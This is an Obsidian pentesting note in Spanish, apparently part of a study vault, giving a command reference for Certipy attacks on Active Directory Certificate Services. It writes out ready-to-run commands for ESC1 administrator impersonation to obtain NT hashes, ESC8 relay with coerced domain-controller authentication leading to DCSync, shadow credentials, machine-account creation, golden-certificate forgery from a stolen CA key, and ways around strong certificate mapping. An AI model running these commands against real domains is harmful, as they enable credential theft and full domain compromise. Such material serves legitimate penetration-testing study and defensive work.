---
tags:
  - Active-Directory
  - Linux
  - Pentesting/Explotacion
Descripción: "Comandos de Certipy: find de plantillas vulnerables, req/auth para ESC1, relay para ESC8, shadow credentials, account y forge (golden cert)"
Fecha de actualización: 2026-11-23
Nota previa: "[[00 - Certipy - qué es y el flujo de ataque a ADCS]]"
Nota siguiente: "[[02 - Shadow credentials y cuentas de máquina con Certipy]]"
Area: "[[Certipy.base|Certipy]]"
---

Referencia operativa. Pon siempre `-dc-ip` y, si el DNS falla, `-ns`. Para relay y PKINIT suele hacer falta la hora sincronizada con el DC (`ntpdate`/`faketime`).

# Enumerar: find

```shell-session
$ certipy find -u user@corp.local -p 'Pass' -dc-ip 10.0.0.5 -stdout -vulnerable
$ certipy find -u user@corp.local -hashes :<NT> -dc-ip 10.0.0.5 -stdout -enabled
```

`-vulnerable -stdout` resume solo lo abusable y por qué (etiqueta el `ESCx`). Sin `-stdout`, vuelca JSON/BloodHound para el grafo. <mark style="background: #FFB8EBA6;">Lee la salida como el árbol de decisión de [[39 - Primer de ADCS]]</mark>: te dice dónde está el fallo.

# ESC1 — SAN arbitrario (el caso insignia)

```shell-session
$ certipy req -u user@corp.local -p 'Pass' -ca 'CORP-CA' -template 'VulnTemplate' -upn administrator@corp.local -dc-ip 10.0.0.5
$ certipy auth -pfx administrator.pfx -dc-ip 10.0.0.5          # PKINIT: TGT + NT hash de administrator
```

<mark style="background: #FF5582A6;">`req` con `-upn`/`-sid` del admin + `auth` = NT hash del admin</mark>. El `-sid` es clave en 2026: inclúyelo para satisfacer el strong mapping cuando puedas, o usa las rutas ESC9/ESC16 cuando no.

# ESC8 — relay a la inscripción web

```shell-session
$ certipy relay -target 'http://ca01.corp.local/certsrv/certfnsh.asp' -template Machine
# coacciona un DC (PetitPotam/PrinterBug) → su auth llega aquí → cert de máquina del DC → DCSync
```

Combínalo con la coerción de [[22 - Coerción de autenticación]]; es la ruta HTTP→cert de [[23 - NTLM Relay]].

# Shadow credentials, account y forge

```shell-session
$ certipy shadow auto -u user@corp.local -p 'Pass' -account 'TARGET$'    # escribe msDS-KeyCredentialLink → NT hash
$ certipy account create -u user@corp.local -p 'Pass' -user 'EVIL$' -pass 'P@ss'   # crea una cuenta de equipo (MAQ)
$ certipy forge -ca-pfx CORP-CA.pfx -upn administrator@corp.local -out admin_forged.pfx   # golden certificate
```

- **`shadow auto`** automatiza el abuso de `GenericWrite`/`AddKeyCredentialLink` sobre una cuenta → certificado → TGT, y restaura el atributo al acabar. Es el camino más limpio desde un `GenericWrite` ([[32 - Tácticas de abuso de ACLs]]).
- **`account`** crea/edita cuentas de equipo (útil para RBCD cuando el `MachineAccountQuota` lo permite).
- <mark style="background: #8000E1A6;">**`forge`** es persistencia de dominio</mark>: con la `.pfx` de la CA robada ([[44 - Persistencia por ADCS y detección]]) fabricas certificados de cualquier usuario sin tocar la CA — el *golden certificate*.

> [!warning]+ ESC9 / ESC16: cuando el strong mapping estorba
> Si el DC exige la extensión de SID (default desde feb-2025), `auth` puede fallar con *"certificate ... no strong mapping"*. Las vías son `ESC9` (plantilla sin la extensión) o `ESC16` (CA que la excluye), o abusar de `-sid`/un UPN manipulable para forzar el mapeo débil. Mecánica en [[43 - Mapeo débil y ESCs modernos (ESC9-ESC17)]].

> [!info]+ Fuentes
> [Certipy wiki — command reference](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference), [SpecterOps — Certified Pre-Owned](https://specterops.io/blog/2021/06/17/certified-pre-owned/). Qué es y el flujo, en [[00 - Certipy - qué es y el flujo de ataque a ADCS]].
